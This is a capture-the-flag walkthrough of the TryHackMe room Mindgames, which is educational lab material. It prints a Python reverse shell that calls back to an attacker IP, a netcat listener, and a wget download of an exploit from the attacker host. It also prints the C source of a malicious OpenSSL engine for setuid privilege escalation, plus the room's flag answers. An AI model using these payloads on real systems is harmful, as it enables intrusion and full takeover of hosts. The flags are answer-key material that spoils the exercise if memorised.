# 🧠 Mindgames — TryHackMe Walkthrough

> "Sometimes, people have bad ideas." — Brainfuck-wrapped code execution leads to a reverse shell, and a leaked OpenSSL setuid capability leads to a custom-engine root exploit.

![Platform](https://img.shields.io/badge/platform-TryHackMe-red)
![Difficulty](https://img.shields.io/badge/difficulty-Medium-orange)
![Category](https://img.shields.io/badge/category-Web%20%7C%20Esolang%20%7C%20LinuxCapabilities-blue)
![Tools](https://img.shields.io/badge/tools-Nmap%20%7C%20Gobuster%20%7C%20dCode%20%7C%20GCC%20%7C%20Netcat-orange)

---

## 📑 Table of Contents

- [Overview](#-overview)
- [Lab Information](https://github.com/RootedByVivek/mindgames-thm-writeup/#%EF%B8%8F-lab-information)
- [Tools Used](https://github.com/RootedByVivek/mindgames-thm-writeup/#%EF%B8%8F-tools-used)
- [Methodology](#-methodology)
  - [1. Reconnaissance — Nmap](#1-reconnaissance--nmap)
  - [2. Directory Brute-Forcing](#2-directory-brute-forcing)
  - [3. Discovering the Brainfuck Code Executor](#3-discovering-the-brainfuck-code-executor)
  - [4. Encoding a Reverse Shell in Brainfuck](#4-encoding-a-reverse-shell-in-brainfuck)
  - [5. Catching the Shell](#5-catching-the-shell)
  - [6. Finding the Privilege Escalation Vector](#6-finding-the-privilege-escalation-vector)
  - [7. Building a Malicious OpenSSL Engine](#7-building-a-malicious-openssl-engine)
  - [8. Transferring the Exploit to the Target](#8-transferring-the-exploit-to-the-target)
  - [9. Root via the OpenSSL Engine](#9-root-via-the-openssl-engine)
  - [10. User Flag](#10-user-flag)
  - [11. Root Flag](#11-root-flag)
- [Room Questions & Answers](#-room-questions--answers)
- [Attack Chain](#-attack-chain)
- [Findings Summary](#-findings-summary)
- [Remediation](https://github.com/RootedByVivek/mindgames-thm-writeup/#%EF%B8%8F-remediation)
- [Disclaimer](https://github.com/RootedByVivek/mindgames-thm-writeup/#%EF%B8%8F-disclaimer)

---

## 🧭 Overview

**Mindgames** is a TryHackMe room whose entire premise is an in-joke: its web app runs arbitrary Python code, but only if that code is first mangled into **Brainfuck**, an esoteric programming language. Once past that layer, a misused Linux capability on `openssl` opens a direct path to root via a custom-built malicious engine.

| | |
|---|---|
| **Room** | [Mindgames — TryHackMe](https://tryhackme.com/room/mindgames) |
| **Target** | `10.49.174.100` (internal lab range) |
| **Attacker host** | Kali Linux |
| **Objective** | Gain initial access, capture `user.txt`, escalate to root, capture `root.txt` |

---

## 🖥️ Lab Information

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 7.6p1 (Ubuntu) |
| 80 | HTTP | Golang `net/http` server, page titled "Mindgames." |

---

## 🛠️ Tools Used

- `nmap` — service/version discovery
- `gobuster` — directory brute-forcing
- [dcode.fr](https://www.dcode.fr/brainfuck-language) — Brainfuck decoder, used to understand the site's example code
- [revshells.com](https://www.revshells.com) — Python reverse shell payload generation
- [md5decrypt.net](https://md5decrypt.net/en/Brainfuck-translator/) — Brainfuck encoder, used to convert the reverse shell payload
- `netcat` — reverse shell listener
- `getcap` — Linux capabilities enumeration
- `gcc` — compiling a malicious OpenSSL engine

---

## 🔬 Methodology

### 1. Reconnaissance — Nmap

```bash
nmap -A 10.49.174.100 --min-rate 1000
```

![Nmap scan results](screenshots/02-nmap-scan.png)

**Result:** Two open ports — SSH (OpenSSH 7.6p1) and HTTP, a Golang `net/http` server with the page title "Mindgames."

---

### 2. Directory Brute-Forcing

```bash
gobuster dir -u http://10.49.174.100/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

![Gobuster finding nothing but redirects](screenshots/03-gobuster-scan.png)

Nothing useful turned up beyond `index.html` redirecting to itself. Whatever this app does, it's all on the front page.

---

### 3. Discovering the Brainfuck Code Executor

Browsing directly to the site revealed the joke:

![Mindgames homepage — "Sometimes, people have bad ideas."](screenshots/04-mindgames-homepage.png)

> *"Ever thought that programming was a little too easy? Well, I have just the product for you. Look at the example code below, then give it a go yourself!"*

The page displayed sample **Brainfuck** code alongside a "Try before you buy" box with a **Run it!** button. To understand what the examples actually did, the "Hello, World" sample was run through dcode.fr's Brainfuck **decoder**:

![dcode.fr decoding the site's example Brainfuck into Python](screenshots/01-dcode-brainfuck-decoder.png)

The decoded output was:

```python
print("Hello, World")
```

That confirmed the mechanism: the page's "Brainfuck interpreter" doesn't execute Brainfuck itself — it decodes Brainfuck **into Python** and runs that Python server-side. Submitting the pre-filled connection example through the "Run it!" box backed this up further, returning a genuine Python traceback:

```
Traceback (most recent call last):
  File "<string>", line 1, in <module>
ConnectionRefusedError: [Errno 111] Connection refused
```

A real Python exception, not a Brainfuck error — proof the backend was running arbitrary decoded Python.

---

### 4. Encoding a Reverse Shell in Brainfuck

With the mechanism confirmed, a reverse shell payload was generated using revshells.com:

![revshells.com generating a Python reverse shell](screenshots/06-revshells-python-payload.png)

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.140.95",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")
```

That Python payload was then run through md5decrypt.net's Brainfuck **encoder**, converting it into the Brainfuck instructions the site's "interpreter" expected:

![md5decrypt.net encoding the Python reverse shell into Brainfuck](screenshots/05-md5decrypt-brainfuck-encode.png)

---

### 5. Catching the Shell

A listener was started locally:

```bash
nc -lvnp 4444
```

With the Brainfuck-encoded reverse shell pasted into the target site's execution box and submitted, the connection landed immediately:

![Reverse shell received as mindgames](screenshots/07-reverse-shell-received.png)

```
connect to [192.168.140.95] from (UNKNOWN) [10.49.174.100] 49622
mindgames@mindgames:~/webserver$
```

✅ Shell access as `mindgames`.

---

### 6. Finding the Privilege Escalation Vector

Rather than checking `sudo -l`, Linux **capabilities** were enumerated instead:

```bash
getcap -r / 2>/dev/null
```

![getcap revealing openssl has cap_setuid](screenshots/08-getcap-openssl-setuid.png)

```
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/bin/openssl = cap_setuid+ep
/home/mindgames/webserver/server = cap_net_bind_service+ep
```

`openssl` carrying `cap_setuid+ep` is a well-known privilege escalation vector — it means `openssl` can change its own UID, and loading a malicious OpenSSL **engine** (a shared library) gives arbitrary code execution at that elevated privilege.

---

### 7. Building a Malicious OpenSSL Engine

A minimal OpenSSL engine was written, calling `setuid(0)` and dropping into a root shell the moment it's loaded:

```c
#include <openssl/engine.h>
#include <unistd.h>
#include <stdlib.h>
static int bind(ENGINE *e, const char *id) {
    setuid(0); setgid(0);
    system("/bin/bash");
}
IMPLEMENT_DYNAMIC_BIND_FN(bind)
IMPLEMENT_DYNAMIC_CHECK_FN()
```

![exploit.c source code](screenshots/09-exploit-c-source.png)

Compiled into a shared library:

```bash
gcc -fPIC -o exploit.o -c exploit.c
gcc -shared -o exploit.so -lcrypto exploit.o
```

![Compiling exploit.c into exploit.so](screenshots/10-gcc-compile-exploit.png)

---

### 8. Transferring the Exploit to the Target

A quick HTTP server hosted the compiled library locally:

```bash
python3 -m http.server 8080
```

![Local HTTP server serving exploit.so](screenshots/11-http-server-hosting.png)

On the target, `wget` pulled it down (after an initial timeout, a retry succeeded):

```bash
wget http://192.168.140.95:8080/exploit.so
```

![wget retrieving exploit.so on the target](screenshots/12-wget-exploit-so.png)

---

### 9. Root via the OpenSSL Engine

```bash
chmod +x exploit.so
openssl req -engine ./exploit.so
```

![Making exploit.so executable and loading it with openssl](screenshots/13-chmod-openssl-engine-load.png)

Loading the engine triggered the `bind()` function immediately, dropping into a root shell.

---

### 10. User Flag

```bash
cd /home
ls
cd mindgames
cat user.txt
```

![Navigating to /home/mindgames and reading user.txt](screenshots/14-user-flag.png)

```
thm{411f7d38247ff441ce4e134b459b6268}
```

---

### 11. Root Flag

```bash
cd /root
ls
cat root.txt
```

![Reading root.txt](screenshots/15-root-flag.png)

```
thm{1974a617cc84c5b51411c283544ee254}
```

---

## ❓ Room Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | User flag. | `thm{411f7d38247ff441ce4e134b459b6268}` |
| 2 | Root flag. | `thm{1974a617cc84c5b51411c283544ee254}` |

---

## 🔗 Attack Chain

```mermaid
flowchart TD
    A["Nmap scan"] -->|SSH 22, HTTP 80 Golang server| B["Gobuster directory brute-force"]
    B -->|nothing but redirects| C["Mindgames homepage: Brainfuck code example"]
    C -->|dcode.fr decoder| D["Confirmed: decodes to executable Python"]
    D -->|revshells.com| E["Python reverse shell payload generated"]
    E -->|md5decrypt.net encoder| F["Payload encoded into Brainfuck"]
    F -->|submitted via Run it! box| G["Shell as mindgames"]
    G -->|getcap -r /| H["openssl has cap_setuid+ep"]
    H -->|exploit.c compiled| I["Malicious OpenSSL engine exploit.so"]
    I -->|transferred via HTTP| J["openssl req -engine ./exploit.so"]
    J --> K["Root shell"]
    K --> L["user.txt and root.txt captured"]
```

---

## 📋 Findings Summary

| # | Finding | Severity | Root Cause |
|---|---------|----------|------------|
| 1 | Web application executes arbitrary user-submitted code | Critical | "Brainfuck interpreter" feature actually decodes and runs arbitrary Python server-side with no sandboxing |
| 2 | `openssl` binary granted `cap_setuid` capability | Critical | Overly permissive Linux capability assignment; any binary capable of loading arbitrary shared libraries should never also hold `cap_setuid` |

---

## 🛡️ Remediation

- **Never expose a live code-execution feature on a public web application**, regardless of the language or obfuscation layer wrapped around it. Esolang wrappers like Brainfuck are obfuscation, not a security control.
- **Audit Linux capabilities, not just `sudoers`.** `getcap -r /` should be part of any hardening review — `cap_setuid` on a binary that loads external code (like `openssl` engines) is equivalent to handing out root.
- **Remove unnecessary capabilities from binaries.** If `openssl` doesn't need `cap_setuid` for its intended use case, strip it with `setcap -r /usr/bin/openssl`.

---

## ⚠️ Disclaimer

This walkthrough documents activity performed against a **deliberately vulnerable TryHackMe lab machine** for educational purposes only. None of the techniques described here should be used against systems you do not own or do not have explicit written authorization to test.

---

## 👤 Author

**Vivek Kumar Singh**

---

*If this walkthrough helped you, consider ⭐ starring the repo.*
